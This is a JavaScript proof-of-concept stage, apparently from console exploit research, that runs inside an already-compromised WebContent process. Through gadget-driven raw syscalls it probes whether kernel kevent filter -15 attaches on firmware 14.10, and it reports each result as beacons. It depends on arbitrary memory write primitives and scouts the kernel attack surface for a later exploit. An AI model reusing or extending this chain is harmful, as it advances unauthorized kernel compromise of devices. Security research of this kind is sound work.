// p902 -- does the Sony kevent filter -15 attach on 14.10 WebContent? (bench hex0x42424242, 2026-12-14)
//
// WHY: findings/SESSION_2026-12-01.md section 16.19 left one axis open on purpose: filter -15
// is "PLAUSIBLE" on 14.10 because only the kqueue() fd was ever known (the 12-10 payload
// called 560 = debug_init instead of kevent = 363). On 2026-12-14 the p901 run measured
// kevent(363) with empty lists returning 0 from WebContent, so the syscall is reachable.
// Whether filter -15 exists on 14.10 has never been measured. This probe measures it.
//
// WHAT THIS CALLS -- read-only: no race, no free, no reclaim. The design 16.19 prescribes:
//     r0  kqueue()
//     r1  kevent(kq, [EV_ADD|EV_ONESHOT, filter -15, ident 0, fflags 0], 1, 0, 0, 0)
//     r2  kevent(kq, 0, 0, evlist, 1, timeout{0,0})        zero timeout: polls, never blocks
//     r3  kevent(kq, [EV_DELETE, filter -15, ident 0], 1, 0, 0, 0)
//     r4  getpid (the process survived every call above)
//
// READING THE RESULT (section 16.19 table):
//     add=0 and del=0                 filter -15 exists and attaches on 14.10
//     add=-1                          rejected; errno NOT read by this probe (see LIMITS)
//     drain=1, flags EV_ERROR         errno is in ev_data
//     a missing K15_SUM_* beacon      the process died in that call: the filter is lethal
//
// LIMITS: errno is not read. targets.errno_fn is the address of libkernel __error(), i.e. a
// pointer-returning call followed by a 32-bit load, and the stock gadget set has no such
// load; guessing one on the bench is how probes die. A -1 is therefore reported as -1. If
// the result is -1, the follow-up is one errno-reading round, built offline with a verified
// gadget. The evlist is pre-painted 0xdeadbeef so "untouched" and "zeroed" are distinct.
//
// ABI (verified in probes that ran, per 16.19): struct kevent = 32 bytes (ident 8 @0,
// filter i16 @8, flags u16 @10, fflags u32 @12, data 8 @16, udata 8 @24); timespec = 16.
// EV_ADD=1, EV_DELETE=2, EV_ONESHOT=0x10, EV_ERROR=0x4000.
//
// ROUND MECHANICS (bench-ext boot.js): round N runs [getpid, ...plan]; round N+1 sees the
// results as POC_PREV, where POC_PREV[0] is that getpid and POC_PREV[1] is plan[0]. A
// return is readable only one round later. Re-assignable globals only.
function kq15_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 5;

  if (!globalThis.K15) {
    globalThis.K15 = { KQUEUE: 0x16a, KEVENT: 0x16b, EV_ADD: 1, EV_DELETE: 2, EV_ONESHOT: 0x10, kq: 0, add: 'na', drain: 'na' };
    const K = globalThis.K15;
    K.ch_add = malloc(0x40);
    K.ch_del = malloc(0x40);
    K.ev = malloc(0x40);
    K.ts = malloc(0x20);
    for (let i = 0; i < 0x40; i += 4) {
      write32(K.ch_add + i, 0);
      write32(K.ch_del + i, 0);
      write32(K.ev + i, 0xdeadbeef);
    }
    // EV_ADD | EV_ONESHOT, filter -15, ident 0, fflags 0, data 0, udata 0
    write16(K.ch_add + 8, 0xfff1);
    write16(K.ch_add + 10, K.EV_ADD | K.EV_ONESHOT);
    // EV_DELETE carries ident and filter
    write16(K.ch_del + 8, 0xfff1);
    write16(K.ch_del + 10, K.EV_DELETE);
    // timespec {0, 0}
    write64(K.ts, 0);
    write64(K.ts + 8, 0);
  }
  const K = globalThis.K15;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 0 : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const base = native_context.stage.backing;
  const u32 = a => stage_view.getUint32(a - base, true);
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];

  let plan;
  if (r === 0) {
    plan = [{ rax: K.KQUEUE, address: T.syscall_wrapper, args: [] }];
  } else if (r === 1) {
    K.kq = s64(P[1]);
    beacon('K15_KQ', 'kqfd=' + K.kq + '|done=1');
    flush_beacons();
    if (!(K.kq > 0 && K.kq < 64)) {
      beacon('K15_SUM_ADD', 'kqfd=' + K.kq + '|add=na|kqueue_refused|done=1');
      flush_beacons();
      plan = getpid();
    } else {
      // beaconed BEFORE the call: if it kills the process, this line is the only record
      beacon('K15_CALL', 'op=add|kq=' + K.kq + '|filter=-15|flags=0x11|ident=0|fflags=0');
      flush_beacons();
      plan = [{ rax: K.KEVENT, address: T.syscall_wrapper, args: [K.kq, K.ch_add, 1, 0, 0, 0] }];
    }
  } else if (r === 2) {
    K.add = s64(P[1]);
    beacon('K15_SUM_ADD', 'kqfd=' + K.kq + '|add=' + K.add + '|errno=not_read|alive=1|done=1');
    flush_beacons();
    if (K.kq <= 0) {
      plan = getpid();
    } else {
      beacon('K15_CALL', 'op=drain|kq=' + K.kq + '|nevents=1|timeout=0');
      flush_beacons();
      plan = [{ rax: K.KEVENT, address: T.syscall_wrapper, args: [K.kq, 0, 0, K.ev, 1, K.ts] }];
    }
  } else if (r === 3) {
    const f = u32(K.ev + 8) & 0xffff;
    const fl = u32(K.ev + 10) & 0xffff;
    const ff = u32(K.ev + 12);
    const d = (BigInt(u32(K.ev + 16)) | (BigInt(u32(K.ev + 20)) << 32n)).toString(16);
    K.drain = s64(P[1]);
    beacon('K15_SUM_DRAIN', 'kqfd=' + K.kq + '|add=' + K.add + '|drain=' + K.drain +
      '|ev_filter=' + f + '|ev_flags=0x' + fl.toString(16) + '|ev_fflags=0x' + ff.toString(16) +
      '|ev_data=0x' + d + '|touched=' + (u32(K.ev) !== 0xdeadbeef ? 1 : 0) + '|alive=1|done=1');
    flush_beacons();
    if (K.kq <= 0) {
      plan = getpid();
    } else {
      beacon('K15_CALL', 'op=del|kq=' + K.kq + '|filter=-15');
      flush_beacons();
      plan = [{ rax: K.KEVENT, address: T.syscall_wrapper, args: [K.kq, K.ch_del, 1, 0, 0, 0] }];
    }
  } else {
    beacon('K15_SUM_DEL', 'kqfd=' + K.kq + '|add=' + K.add + '|drain=' + K.drain + '|del=' + s64(P[1]) +
      '|errno=not_read|alive=1|done=1');
    flush_beacons();
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0'];
  return plan;
}

function kq15_done() {
  return (globalThis.POC_ROUND || 0) >= 4;
}

var poc_run = kq15_run;
var poc_done = kq15_done;
